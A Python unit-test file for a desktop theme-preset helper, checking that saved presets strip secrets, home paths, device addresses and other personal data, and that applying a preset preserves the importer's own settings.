#!/usr/bin/env python3
"""Tests for preset sanitization and expansion in presets_helper.py."""

import contextlib
import copy
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest

# Add scripts directory to sys.path
SCRIPTS_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if SCRIPTS_DIR not in sys.path:
    sys.path.insert(0, SCRIPTS_DIR)

import presets_helper


class TestPresetsHelper(unittest.TestCase):
    def setUp(self):
        self.home_dir = "/home/testuser"

    def test_user_data_removal(self):
        """Teste 1: Confirm that googleDrive, search aliases and behavioral search preferences are removed, while overview search appearance remains."""
        input_data = {
            "search": {
                "enableSystemControls": True,
                "enableMathPreview": True,
                "engineBaseUrl": "https://www.google.com/search?q=",
                "positionStyle": "center",
                "centerVerticalRatio": 0.35,
                "baseWidth": 620,
                "bestMatch": {
                    "enable": True,
                    "secondaryActions": 3,
                    "uniformList": True
                },
                "appearance": {
                    "accentPanels": True,
                    "panelWidth": 900
                },
                "aliases": [
                    {"trigger": "g", "command": "google"},
                    {"trigger": "y", "command": "youtube"}
                ]
            },
            "googleDrive": {
                "enabled": True,
                "backupFolders": ["/home/testuser/Documents"],
                "syncInterval": "1d",
                "lastSyncTime": "2026-08-18T00:00:00Z"
            },
            "bar": {
                "height": 48
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        self.assertNotIn("googleDrive", sanitized)
        self.assertIn("search", sanitized)
        self.assertNotIn("aliases", sanitized["search"])
        self.assertNotIn("enableSystemControls", sanitized["search"])
        self.assertNotIn("enableMathPreview", sanitized["search"])
        self.assertNotIn("engineBaseUrl", sanitized["search"])
        self.assertEqual(sanitized["search"]["positionStyle"], "center")
        self.assertEqual(sanitized["search"]["centerVerticalRatio"], 0.35)
        self.assertEqual(sanitized["search"]["baseWidth"], 620)
        self.assertTrue(sanitized["search"]["bestMatch"]["enable"])
        self.assertEqual(sanitized["search"]["appearance"]["panelWidth"], 900)
        self.assertEqual(sanitized["bar"]["height"], 48)

    def test_secrets_removal(self):
        """Teste 2: Verify recursive removal of secrets with varied casing/naming conventions."""
        input_data = {
            "services": {
                "gmail": {
                    "client_id": "test_client_id",
                    "client_secret": "super_secret_client_secret",
                    "refresh_token": "ya29.secret_refresh_token",
                    "accessToken": "secret_access_token"
                },
                "ticktick": {
                    "ticktick_client_id": "tick_id",
                    "ticktick_client_secret": "tick_secret",
                    "ticktick_access_token": "tick_token"
                },
                "ai": {
                    "geminiApiKey": "AIzaSySecretApiKey",
                    "provider": "google",
                    "model": "gemini-2.5-flash"
                }
            },
            "auth": {
                "password": "mypassword123",
                "passwd": "otherpasswd",
                "cookie": "session=abc123xyz"
            },
            "appearance": {
                "palette": "vynx"
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        # Check that secret keys are removed
        services = sanitized.get("services", {})
        gmail = services.get("gmail", {})
        self.assertNotIn("client_secret", gmail)
        self.assertNotIn("refresh_token", gmail)
        self.assertNotIn("accessToken", gmail)

        ticktick = services.get("ticktick", {})
        self.assertNotIn("ticktick_client_secret", ticktick)
        self.assertNotIn("ticktick_access_token", ticktick)

        ai = services.get("ai", {})
        self.assertNotIn("geminiApiKey", ai)
        self.assertEqual(ai.get("provider"), "google")
        self.assertEqual(ai.get("model"), "gemini-2.5-flash")

        auth = sanitized.get("auth", {})
        self.assertNotIn("password", auth)
        self.assertNotIn("passwd", auth)
        self.assertNotIn("cookie", auth)

        self.assertEqual(sanitized["appearance"]["palette"], "vynx")

    def test_foreign_home_sanitization(self):
        """Teste 3: Confirm foreign /home/otheruser and /var/home/otheruser are transformed to $HOME."""
        input_data = {
            "background": {
                "wallpaperPath": "/home/otheruser/Pictures/wall.jpg"
            },
            "profile": {
                "avatar": "/var/home/silverblueuser/avatar.png"
            },
            "local": {
                "customPath": "/home/testuser/MyFiles/doc.pdf"
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        self.assertEqual(sanitized["background"]["wallpaperPath"], "$HOME/Pictures/wall.jpg")
        self.assertEqual(sanitized["profile"]["avatar"], "$HOME/avatar.png")
        self.assertEqual(sanitized["local"]["customPath"], "$HOME/MyFiles/doc.pdf")

    def test_known_paths_normalization(self):
        """Teste 4: Normalize Screen Record, Screen Snip, and LocalSend paths."""
        input_data = {
            "screenRecord": {
                "savePath": "/home/otheruser/Videos/CustomRecordings"
            },
            "screenSnip": {
                "savePath": "/home/otheruser/Pictures/Screenshots"
            },
            "localsend": {
                "downloadPath": "/opt/custom/localsend"
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        self.assertEqual(sanitized["screenRecord"]["savePath"], "$HOME/Videos/CustomRecordings")
        self.assertEqual(sanitized["screenSnip"]["savePath"], "$HOME/Pictures/Screenshots")
        # /opt/custom/localsend is absolute outside /home, so fallback $HOME/Downloads is used
        self.assertEqual(sanitized["localsend"]["downloadPath"], "$HOME/Downloads")

    def test_monitors_reset(self):
        """Teste 5: Ensure machine-specific monitor connector names are reset."""
        input_data = {
            "background": {
                "widgets": {
                    "showOnlyOnSingleMonitor": True,
                    "targetMonitor": "DP-2"
                }
            },
            "bar": {
                "onlyShowOnSingleMonitor": True,
                "singleMonitorName": "HDMI-A-1",
                "screenList": ["DP-1", "DP-2"],
                "floatingNotch": {
                    "onlyShowOnSingleMonitor": True,
                    "singleMonitorName": "eDP-1"
                }
            },
            "interactions": {
                "touchGestures": {
                    "targetMonitor": "DP-3"
                }
            },
            "notifications": {
                "monitor": {
                    "enable": True,
                    "name": "HDMI-A-2"
                }
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        self.assertFalse(sanitized["background"]["widgets"]["showOnlyOnSingleMonitor"])
        self.assertEqual(sanitized["background"]["widgets"]["targetMonitor"], "")
        self.assertFalse(sanitized["bar"]["onlyShowOnSingleMonitor"])
        self.assertEqual(sanitized["bar"]["singleMonitorName"], "")
        self.assertEqual(sanitized["bar"]["screenList"], [])
        self.assertFalse(sanitized["bar"]["floatingNotch"]["onlyShowOnSingleMonitor"])
        self.assertEqual(sanitized["bar"]["floatingNotch"]["singleMonitorName"], "")
        self.assertEqual(sanitized["interactions"]["touchGestures"]["targetMonitor"], "auto")
        self.assertFalse(sanitized["notifications"]["monitor"]["enable"])
        self.assertEqual(sanitized["notifications"]["monitor"]["name"], "")

    def test_visual_values_preserved(self):
        """Teste 6: Verify legitimate visual styling options are preserved intact."""
        input_data = {
            "appearance": {
                "rounding": {
                    "normal": 17,
                    "large": 23,
                    "windowRounding": 16
                },
                "transparency": {
                    "enable": True,
                    "opacity": 0.85
                },
                "animations": {
                    "enable": True,
                    "speed": 1.0
                }
            },
            "bar": {
                "height": 42,
                "position": "top"
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        self.assertEqual(sanitized["appearance"]["rounding"]["normal"], 17)
        self.assertEqual(sanitized["appearance"]["rounding"]["windowRounding"], 16)
        self.assertTrue(sanitized["appearance"]["transparency"]["enable"])
        self.assertEqual(sanitized["appearance"]["transparency"]["opacity"], 0.85)
        self.assertEqual(sanitized["bar"]["height"], 42)
        self.assertEqual(sanitized["bar"]["position"], "top")

    def test_dock_blacklist_and_sanitization(self):
        """Teste 7: Verify dock apps and dock widgets are sanitized/blacklisted while visual styles remain."""
        input_data = {
            "dock": {
                "enable": True,
                "dockStyle": "floating",
                "height": 64,
                "dockRadius": 20,
                "enableShapeMask": True,
                "shapeMask": "Circle",
                "enableMagnification": True,
                "magnificationScale": 1.7,
                # Blacklisted dock apps and user items:
                "pinnedApps": ["kitty", "discord", "obsidian"],
                "pinnedFiles": ["/home/testuser/notes.txt"],
                "appGroups": [{"id": "work", "apps": ["slack", "zoom"]}],
                "order": ["pin", "app:kitty", "app:discord", "runningApps", "media", "trash"],
                "ignoredAppRegexes": ["^steam_app_.*"],
                "livePreviewAppId": "org.mozilla.firefox",
                # Blacklisted dock widgets:
                "enableMediaWidget": True,
                "enableWeatherWidget": True,
                "enableSportsWidget": True,
                "enableLivePreviewWidget": True,
                "livePreviewSlots": 3,
                "livePreviewPaintCursor": True,
                "livePreviewCaptureMode": "visible",
                "livePreviewFollowActiveWindow": True,
                "showPhoneButton": True,
                "showTrashButton": True,
                "showOverviewButton": True,
                "showPinButton": True
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        dock = sanitized.get("dock", {})
        # Visual styling preserved
        self.assertTrue(dock.get("enable"))
        self.assertEqual(dock.get("dockStyle"), "floating")
        self.assertEqual(dock.get("height"), 64)
        self.assertEqual(dock.get("dockRadius"), 20)
        self.assertTrue(dock.get("enableShapeMask"))
        self.assertEqual(dock.get("shapeMask"), "Circle")
        self.assertTrue(dock.get("enableMagnification"))
        self.assertEqual(dock.get("magnificationScale"), 1.7)

        # Blacklisted dock items and widgets stripped
        for key in presets_helper.DOCK_BLACKLIST_KEYS:
            self.assertNotIn(key, dock, f"Key {key} should have been blacklisted and stripped from dock preset")

    def test_dock_preserved_on_apply(self):
        """Teste 8: Verify that applying (merging) a preset preserves the importing user's existing dock configuration."""
        import tempfile
        import json

        with tempfile.TemporaryDirectory() as tmpdir:
            preset_file = os.path.join(tmpdir, "MyPreset.json")
            target_config = os.path.join(tmpdir, "config.json")

            # Preset with theme styling but sanitized dock (no pinnedApps or dock widgets)
            preset_data = {
                "appearance": {"palette": "catppuccin"},
                "dock": {
                    "enable": True,
                    "dockStyle": "islands",
                    "height": 50
                }
            }
            with open(preset_file, 'w', encoding='utf-8') as f:
                json.dump(preset_data, f)

            # User B's existing config with their own dock apps and widgets
            user_b_config = {
                "appearance": {"palette": "nord"},
                "dock": {
                    "pinnedApps": ["firefox", "alacritty"],
                    "pinnedFiles": [f"{self.home_dir}/Documents"],
                    "appGroups": [{"id": "dev", "apps": ["code", "nvim"]}],
                    "order": ["pin", "app:firefox", "app:alacritty", "runningApps"],
                    "enableMediaWidget": True,
                    "enableWeatherWidget": False,
                    "showTrashButton": True
                }
            }
            with open(target_config, 'w', encoding='utf-8') as f:
                json.dump(user_b_config, f)

            # Merge preset onto the user's config
            presets_helper.merge(preset_file, target_config, target_config, tmpdir, "MyPreset")

            with open(target_config, 'r', encoding='utf-8') as f:
                expanded = json.load(f)

            # Preset visual properties applied
            self.assertEqual(expanded["appearance"]["palette"], "catppuccin")
            self.assertEqual(expanded["dock"]["dockStyle"], "islands")
            self.assertEqual(expanded["dock"]["height"], 50)

            # User B's dock items and widgets preserved
            self.assertEqual(expanded["dock"]["pinnedApps"], ["firefox", "alacritty"])
            self.assertEqual(expanded["dock"]["pinnedFiles"], [f"{self.home_dir}/Documents"])
            self.assertEqual(len(expanded["dock"]["appGroups"]), 1)
            self.assertEqual(expanded["dock"]["order"], ["pin", "app:firefox", "app:alacritty", "runningApps"])
            self.assertTrue(expanded["dock"]["enableMediaWidget"])
            self.assertFalse(expanded["dock"]["enableWeatherWidget"])
            self.assertTrue(expanded["dock"]["showTrashButton"])

    def test_user_profile_and_banner_path_normalization(self):
        """Teste 9: Banner path is normalized to $HOME; profile picture paths are dropped."""
        input_data = {
            "userProfile": {
                "imageStyle": "custom",
                "imagePath": "/home/testuser/Pictures/avatars/user.gif"
            },
            "sidebar": {
                "enableBanner": True,
                "bannerImage": "/var/home/otheruser/Pictures/banner.png",
                "dashboardHeader": {
                    "profileImagePath": "/home/testuser/Pictures/avatars/user.gif"
                }
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        # The banner ships with the preset, so its path stays portable.
        self.assertEqual(sanitized["sidebar"]["bannerImage"], "$HOME/Pictures/banner.png")
        # The profile picture never does: it is the author's own avatar.
        self.assertNotIn("imagePath", sanitized["userProfile"])
        self.assertNotIn("profileImagePath", sanitized["sidebar"]["dashboardHeader"])
        self.assertEqual(sanitized["userProfile"]["imageStyle"], "custom")

    def test_wallpaper_banner_fallback_and_avatar_stripping_on_apply(self):
        """Teste 10: merge() falls back to bundled wallpaper/banner assets when preset paths do not exist, and the author's avatar paths never travel."""
        import tempfile
        import json

        with tempfile.TemporaryDirectory() as tmpdir:
            preset_file = os.path.join(tmpdir, "NeonTheme.json")
            target_config = os.path.join(tmpdir, "config.json")
            
            # Create companion asset files in preset directory
            profile_asset = os.path.join(tmpdir, "NeonTheme_profile.gif")
            banner_asset = os.path.join(tmpdir, "NeonTheme_banner.jpg")
            wall_asset = os.path.join(tmpdir, "NeonTheme.png")
            open(profile_asset, 'w').close()
            open(banner_asset, 'w').close()
            open(wall_asset, 'w').close()

            # Preset with non-existent foreign paths
            preset_data = {
                "background": {
                    "wallpaperPath": "/home/foreignuser/wallpaper.png"
                },
                "userProfile": {
                    "imageStyle": "custom",
                    "imagePath": "/home/foreignuser/avatar.gif"
                },
                "sidebar": {
                    "enableBanner": True,
                    "bannerImage": "/home/foreignuser/banner.jpg",
                    "dashboardHeader": {
                        "profileImagePath": "/home/foreignuser/avatar.gif"
                    }
                }
            }
            with open(preset_file, 'w', encoding='utf-8') as f:
                json.dump(preset_data, f)

            presets_helper.merge(preset_file, target_config, target_config, tmpdir, "NeonTheme")

            with open(target_config, 'r', encoding='utf-8') as f:
                expanded = json.load(f)

            self.assertEqual(expanded["background"]["wallpaperPath"], wall_asset)
            self.assertEqual(expanded["sidebar"]["bannerImage"], banner_asset)
            # The profile picture is personal: merge() strips it instead of
            # pointing the importer's avatar at the author's file.
            self.assertNotIn("imagePath", expanded.get("userProfile", {}))
            self.assertNotIn("profileImagePath", expanded.get("sidebar", {}).get("dashboardHeader", {}))


def populate(patterns, value):
    """Build a config with every dotted pattern present, '*' as a literal key."""
    data = {}
    for pattern in patterns:
        concrete = ["w1" if part == "*" else part for part in pattern.split(".")]
        presets_helper.set_path(data, concrete, value)
    return data


class TestPersonalDataStripping(unittest.TestCase):
    """Nothing in PERSONAL_PATHS may survive into a saved preset."""

    def setUp(self):
        self.home_dir = "/home/testuser"

    def test_every_personal_path_is_stripped(self):
        data = populate(presets_helper.PERSONAL_PATHS, "LEAK")
        sanitized = presets_helper.sanitize_data(data, self.home_dir)
        for pattern in presets_helper.PERSONAL_PATHS:
            self.assertEqual(
                presets_helper.find_paths(sanitized, pattern), [],
                f"{pattern} survived sanitization")

    def test_personal_paths_are_all_restored_on_apply(self):
        """Drift guard: anything stripped on save must be handed back on load."""
        for pattern in presets_helper.PERSONAL_PATHS:
            self.assertIn(pattern, presets_helper.LOCAL_ONLY_PATHS)

    def test_bluetooth_macs_and_contacts_do_not_travel(self):
        data = {
            "bluetoothDeviceImages": [{"mac": "34:E3:FB:8D:1C:AC", "image": "device.png"}],
            "soundcore": {"macAddress": "E8:EE:CC:96:31:3A", "enableEqualizer": True},
            "phone": {"contacts": {"favoriteIds": ["86r812-4D472D3B45"], "showAvatars": True}},
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(data), self.home_dir)
        self.assertNotIn("bluetoothDeviceImages", sanitized)
        self.assertNotIn("macAddress", sanitized["soundcore"])
        self.assertNotIn("favoriteIds", sanitized["phone"]["contacts"])
        # Styling next to the stripped keys is untouched.
        self.assertTrue(sanitized["soundcore"]["enableEqualizer"])
        self.assertTrue(sanitized["phone"]["contacts"]["showAvatars"])

    def test_desktop_widget_photos_travel(self):
        data = {"background": {"widgets": {
            "photo_pill_2x1": {"imagePath": f"{self.home_dir}/Downloads/me.png", "radius": 12},
            "showOnlyOnSingleMonitor": True,
        }}}
        sanitized = presets_helper.sanitize_data(copy.deepcopy(data), self.home_dir)
        widget = sanitized["background"]["widgets"]["photo_pill_2x1"]
        self.assertEqual(widget["imagePath"], "$HOME/Downloads/me.png")
        self.assertEqual(widget.get("asset"), "photo0")
        self.assertEqual(widget["radius"], 12)

    def test_weather_location_does_not_travel(self):
        """A preset would otherwise say where its author lives. The city and
        the GPS switch are dropped as a pair: dropping only the city would
        leave the importer pinned to nowhere."""
        data = {"bar": {"weather": {"enable": True, "enableGPS": False,
                                    "city": "Grenoble", "fetchInterval": 10}}}
        sanitized = presets_helper.sanitize_data(copy.deepcopy(data), self.home_dir)
        weather = sanitized["bar"]["weather"]
        self.assertNotIn("city", weather)
        self.assertNotIn("enableGPS", weather)
        # Whether the widget is shown at all is a look, and it stays.
        self.assertTrue(weather["enable"])
        self.assertEqual(weather["fetchInterval"], 10)

    def test_weather_units_are_never_applied(self):
        """Like the interface language, units are the reader's choice: a
        preset from a US author must not flip anyone to Fahrenheit."""
        self.assertIn("bar.weather.useUSCS", presets_helper.LOCAL_ONLY_PATHS)

    def test_phone_addresses_and_accounts_do_not_travel(self):
        """The phone tabs hold the address of a device on the author's own
        network, and the booru tab holds an account name."""
        data = {
            "phone": {
                "scrcpy": {"wirelessIp": "192.168.1.42:5555", "bitRate": "8M"},
                "webcam": {"wifiIp": "192.168.1.42", "resolution": "1280x720"},
                "microphone": {"wifiIp": "192.168.1.42", "connection": "wifi"},
            },
            "sidebar": {"booru": {"zerochan": {"username": "someone"}}},
            "interactions": {"touchGestures": {"deviceId": "elan1200:00-touchpad",
                                               "enable": True}},
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(data), self.home_dir)
        self.assertNotIn("wirelessIp", sanitized["phone"]["scrcpy"])
        self.assertNotIn("wifiIp", sanitized["phone"]["webcam"])
        self.assertNotIn("wifiIp", sanitized["phone"]["microphone"])
        self.assertNotIn("username", sanitized["sidebar"]["booru"]["zerochan"])
        self.assertNotIn("deviceId", sanitized["interactions"]["touchGestures"])
        # The settings beside them describe a setup, not a machine.
        self.assertEqual(sanitized["phone"]["scrcpy"]["bitRate"], "8M")
        self.assertEqual(sanitized["phone"]["webcam"]["resolution"], "1280x720")
        self.assertTrue(sanitized["interactions"]["touchGestures"]["enable"])

    def test_photo_instance_pictures_travel(self):
        """Each photo widget instance carries its own picture and travels with the preset."""
        data = {"background": {"activeWidgets": [
            {"id": "a", "widgetId": "photo", "x": 0, "y": 0, "imagePath": f"{self.home_dir}/Pictures/a.png"},
            {"id": "b", "widgetId": "photo", "x": 10, "y": 0},
        ]}}
        sanitized = presets_helper.sanitize_data(copy.deepcopy(data), self.home_dir)
        widgets = sanitized["background"]["activeWidgets"]
        self.assertEqual(widgets[0]["imagePath"], "$HOME/Pictures/a.png")
        self.assertEqual(widgets[0].get("asset"), "photo0")
        self.assertEqual(widgets[0]["widgetId"], "photo")
        self.assertEqual(widgets[1]["x"], 10)

    def test_depth_effect_stays_on_its_machine(self):
        """The depth effect runs on models downloaded to one machine, and its
        per-picture choices are keyed by the author's file paths: a preset
        neither carries it nor overrides the importer's own."""
        author = {"background": {"wallpaperPath": "/tmp/wall.png", "depthEffect": {
            "enable": True, "model": "anime", "outline": True, "notify": True,
            "wallpapers": [{"path": f"{self.home_dir}/Pictures/wall.png", "model": "general"}]}}}
        sanitized = presets_helper.sanitize_data(copy.deepcopy(author), self.home_dir)
        self.assertNotIn("depthEffect", sanitized["background"])
        self.assertIn("wallpaperPath", sanitized["background"])

        # A preset saved before the blacklist still carries it; applying one
        # keeps the importer's setting, whatever the preset says.
        importer = {"background": {"depthEffect": {"enable": False, "model": "",
            "outline": False, "notify": True, "wallpapers": []}}}
        merged = copy.deepcopy(author)
        presets_helper.restore_local_only(merged, importer)
        self.assertEqual(merged["background"]["depthEffect"], importer["background"]["depthEffect"])

    def test_localsend_and_phone_toggles_do_not_travel(self):
        """LocalSend and Phone config toggles must not travel in presets,
        and must not be overwritten when applying presets."""
        data = {
            "localsend": {
                "autoStart": False,
                "showNotifications": False,
                "preferPopupOverNotification": False,
                "downloadPath": "/opt/custom/downloads",
            },
            "phone": {
                "kdeconnectEnabled": False,
                "remoteCommands": False,
                "mirrorNotificationsToDesktop": False,
                "showPeripheralCards": False,
                "contacts": {"enabled": False, "showAvatars": True},
                "scrcpy": {
                    "useWireless": True,
                    "autoWirelessIp": False,
                    "pinAdbPort": True,
                    "manageAdbConnection": False,
                    "autoResume": False,
                    "embed": {"enabled": False},
                    "recording": {"folder": "/custom/recordings"},
                    "bitRate": "16M",
                },
            },
            "background": {
                "widgets": {
                    "send_drop": {
                        "localsendIp": "192.168.1.100",
                        "localsendAlias": "MyPhone",
                        "kdeDevice": "device123",
                    }
                }
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(data), self.home_dir)

        # LocalSend toggles stripped on save
        self.assertNotIn("autoStart", sanitized["localsend"])
        self.assertNotIn("showNotifications", sanitized["localsend"])
        self.assertNotIn("preferPopupOverNotification", sanitized["localsend"])
        self.assertEqual(sanitized["localsend"]["downloadPath"], "$HOME/Downloads")

        # Phone toggles stripped on save
        self.assertNotIn("kdeconnectEnabled", sanitized["phone"])
        self.assertNotIn("remoteCommands", sanitized["phone"])
        self.assertNotIn("mirrorNotificationsToDesktop", sanitized["phone"])
        self.assertNotIn("showPeripheralCards", sanitized["phone"])
        self.assertNotIn("enabled", sanitized["phone"]["contacts"])
        self.assertNotIn("useWireless", sanitized["phone"]["scrcpy"])
        self.assertNotIn("autoWirelessIp", sanitized["phone"]["scrcpy"])
        self.assertNotIn("pinAdbPort", sanitized["phone"]["scrcpy"])
        self.assertNotIn("manageAdbConnection", sanitized["phone"]["scrcpy"])
        self.assertNotIn("autoResume", sanitized["phone"]["scrcpy"])
        self.assertNotIn("enabled", sanitized["phone"]["scrcpy"]["embed"])
        self.assertNotIn("folder", sanitized["phone"]["scrcpy"]["recording"])

        # Send drop widget hardware/device IDs stripped
        send_drop = sanitized["background"]["widgets"]["send_drop"]
        self.assertNotIn("localsendIp", send_drop)
        self.assertNotIn("localsendAlias", send_drop)
        self.assertNotIn("kdeDevice", send_drop)

        # Style options still travel
        self.assertTrue(sanitized["phone"]["contacts"]["showAvatars"])
        self.assertEqual(sanitized["phone"]["scrcpy"]["bitRate"], "16M")

        # Verify restore_local_only preserves local user's toggles
        importer = {
            "localsend": {
                "autoStart": True,
                "showNotifications": True,
                "preferPopupOverNotification": True,
                "downloadPath": "/home/importer/Downloads",
            },
            "phone": {
                "kdeconnectEnabled": True,
                "remoteCommands": True,
                "mirrorNotificationsToDesktop": True,
                "showPeripheralCards": True,
                "contacts": {"enabled": True},
                "scrcpy": {
                    "useWireless": False,
                    "autoWirelessIp": True,
                    "pinAdbPort": False,
                    "manageAdbConnection": True,
                    "autoResume": True,
                    "embed": {"enabled": True},
                    "recording": {"folder": "/home/importer/Videos"},
                }
            }
        }
        merged = copy.deepcopy(data)
        presets_helper.restore_local_only(merged, importer)
        self.assertTrue(merged["localsend"]["autoStart"])
        self.assertTrue(merged["localsend"]["showNotifications"])
        self.assertTrue(merged["localsend"]["preferPopupOverNotification"])
        self.assertEqual(merged["localsend"]["downloadPath"], "/home/importer/Downloads")
        self.assertTrue(merged["phone"]["kdeconnectEnabled"])
        self.assertTrue(merged["phone"]["remoteCommands"])
        self.assertTrue(merged["phone"]["mirrorNotificationsToDesktop"])
        self.assertTrue(merged["phone"]["showPeripheralCards"])
        self.assertTrue(merged["phone"]["contacts"]["enabled"])
        self.assertFalse(merged["phone"]["scrcpy"]["useWireless"])
        self.assertTrue(merged["phone"]["scrcpy"]["autoWirelessIp"])
        self.assertFalse(merged["phone"]["scrcpy"]["pinAdbPort"])
        self.assertTrue(merged["phone"]["scrcpy"]["manageAdbConnection"])
        self.assertTrue(merged["phone"]["scrcpy"]["autoResume"])
        self.assertTrue(merged["phone"]["scrcpy"]["embed"]["enabled"])
        self.assertEqual(merged["phone"]["scrcpy"]["recording"]["folder"], "/home/importer/Videos")



# Types that can carry an address, an account or a hardware id. A bool named
# `autoWirelessIp` is a mode, not a machine, so only these are audited.
IDENTITY_TYPES = ("string", "var", "list<string>", "list<var>")

# The tail of a property name that means "this belongs to one person or one
# machine". Matched against the last segment only, case- and underscore-
# insensitively, so `wifiIp`, `wireless_ip` and `WifiIP` all read the same.
IDENTITY_SUFFIXES = re.compile(
    r"(ip|mac|serial|username|deviceid|contactid|hostname|host|address"
    r"|phonenumber|imei|uuid)$")

# Keys the audit finds that are published on purpose. Each one is a decision,
# so each one is written down here rather than quietly excluded.
IDENTITY_ALLOWED = {
    # A public resolver everybody may use, shown to the importer before an
    # apply by the risk scan rather than hidden from them by the sanitiser.
    "dnsOverTls.serverAddress",
    "dnsOverTls.fallbackAddress",
}


def blank_qml_noise(text):
    """Replace comments and string bodies with spaces, keeping the layout.

    Brace depth is what tells one option group from the next, and a brace
    inside a comment or a shell command in a string counts just as much to a
    naive scan -- one of them is enough to file every option after it under
    the wrong group, quietly.
    """
    out = []
    state = None  # None | '"' | "'" | '`' | '//' | '/*'
    index = 0
    while index < len(text):
        char = text[index]
        pair = text[index:index + 2]
        if state is None:
            if pair == "//":
                state = "//"
                out.append("  ")
                index += 2
                continue
            if pair == "/*":
                state = "/*"
                out.append("  ")
                index += 2
                continue
            if char in "\"'`":
                state = char
                out.append(char)
                index += 1
                continue
            out.append(char)
            index += 1
            continue
        if state == "//":
            if char == "\n":
                state = None
                out.append(char)
            else:
                out.append(" ")
            index += 1
            continue
        if state == "/*":
            if pair == "*/":
                state = None
                out.append("  ")
                index += 2
                continue
            out.append(char if char == "\n" else " ")
            index += 1
            continue
        # Inside a string.
        if char == "\\":
            out.append("  ")
            index += 2
            continue
        if char == state:
            state = None
            out.append(char)
            index += 1
            continue
        out.append(char if char == "\n" else " ")
        index += 1
    return "".join(out)


def config_qml_leaves():
    """Every settable option in Config.qml, as (dotted path, declared type).

    Nesting is tracked by brace depth, which is enough because the file only
    ever nests options inside `property JsonObject <name>: JsonObject {`.
    """
    root = os.path.dirname(os.path.dirname(os.path.abspath(presets_helper.__file__)))
    qml = os.path.join(root, "modules", "common", "Config.qml")
    if not os.path.exists(qml):
        return None
    with open(qml, encoding="utf-8") as handle:
        lines = blank_qml_noise(handle.read()).split("\n")

    path, opened_at, depth, leaves = [], [], 0, []
    for line in lines:
        stripped = line.strip()
        nested = re.match(r"property\s+(?:JsonObject|Item)\s+(\w+)\s*:\s*\w+\s*\{", stripped)
        if nested:
            path.append(nested.group(1))
            opened_at.append(depth + stripped.count("{") - stripped.count("}"))
        else:
            leaf = re.match(r"property\s+([\w<>]+)\s+(\w+)\s*:", stripped)
            if leaf:
                leaves.append((".".join(path + [leaf.group(2)]), leaf.group(1)))
        depth += stripped.count("{") - stripped.count("}")
        while opened_at and depth < opened_at[-1]:
            opened_at.pop()
            path.pop()
    return leaves


class TestPersonalPathAudit(unittest.TestCase):
    """Read Config.qml and find what the exclusion lists have not caught yet.

    Every personal path found so far was found by someone noticing it in a
    published preset -- a city, a phone's address on its owner's network, an
    account name. This walks the option tree instead, so the next one is a
    failing test rather than a stranger's config.
    """

    def setUp(self):
        self.leaves = config_qml_leaves()
        if self.leaves is None:
            self.skipTest("Config.qml is not next to this checkout")

    def test_the_parser_still_understands_config_qml(self):
        """A guard that stops reading the file stops guarding, silently."""
        self.assertGreater(len(self.leaves), 500)
        paths = dict(self.leaves)
        self.assertEqual(paths.get("bar.weather.city"), "string")
        self.assertEqual(paths.get("bar.cornerStyle"), "int")

    def test_no_exclusion_path_is_dead(self):
        """Every pattern must name an option that exists.

        A pattern with the wrong nesting matches nothing and strips nothing,
        and the tests around it still pass because they build their fixture
        from the same wrong path. This is the only place that notices.
        """
        real = {path for path, _ in self.leaves}
        groups = set()
        for path in real:
            parts = path.split(".")
            for cut in range(1, len(parts)):
                groups.add(".".join(parts[:cut]))
        dead = []
        for pattern in presets_helper.LOCAL_ONLY_PATHS:
            expression = re.compile(
                "^" + re.escape(pattern).replace("\\*", "[^.]+") + "$")
            if any(expression.match(candidate) for candidate in real | groups):
                continue
            dead.append(pattern)
        self.assertEqual(dead, [], "\n".join([
            "These patterns match no option in Config.qml, so they protect",
            "nothing. Check the nesting -- most settings live under a group:", *dead]))

    def test_no_unclaimed_identity_key_ships(self):
        unclaimed = []
        for path, kind in self.leaves:
            if kind not in IDENTITY_TYPES:
                continue
            name = path.split(".")[-1].lower().replace("_", "")
            if not IDENTITY_SUFFIXES.search(name):
                continue
            if path in IDENTITY_ALLOWED or path in presets_helper.LOCAL_ONLY_PATHS:
                continue
            if presets_helper.is_sensitive_key(path.split(".")[-1]):
                continue
            unclaimed.append(path)
        self.assertEqual(unclaimed, [], "\n".join([
            "These options read like an address, an account or a piece of",
            "hardware, and a preset would publish them as they are. Add each",
            "one to PERSONAL_PATHS, or to IDENTITY_ALLOWED if it really is",
            "meant to travel:", *unclaimed]))


class TestPresetMerge(unittest.TestCase):
    """merge() layers a preset over a config instead of replacing it."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.preset_path = os.path.join(self.tmp.name, "Theme.json")
        self.config_path = os.path.join(self.tmp.name, "config.json")

    def write(self, path, data):
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f)

    def merge(self, preset, config, preset_name="Theme"):
        self.write(self.preset_path, preset)
        self.write(self.config_path, config)
        presets_helper.merge(self.preset_path, self.config_path, self.config_path,
                             self.tmp.name, preset_name)
        with open(self.config_path, encoding="utf-8") as f:
            return json.load(f)

    def test_secrets_and_user_data_survive(self):
        """The bug this replaces: applying a shared preset wiped these."""
        merged = self.merge(
            preset={"appearance": {"palette": "catppuccin"}},
            config={
                "ai": {"apiKey": "sk-live-secret"},
                "googleDrive": {"enabled": True, "refreshToken": "ya29.token"},
                "search": {"aliases": [{"trigger": "g", "command": "google"}]},
                "dock": {"pinnedApps": ["firefox"]},
                "appearance": {"palette": "nord"},
            })
        self.assertEqual(merged["ai"]["apiKey"], "sk-live-secret")
        self.assertEqual(merged["googleDrive"]["refreshToken"], "ya29.token")
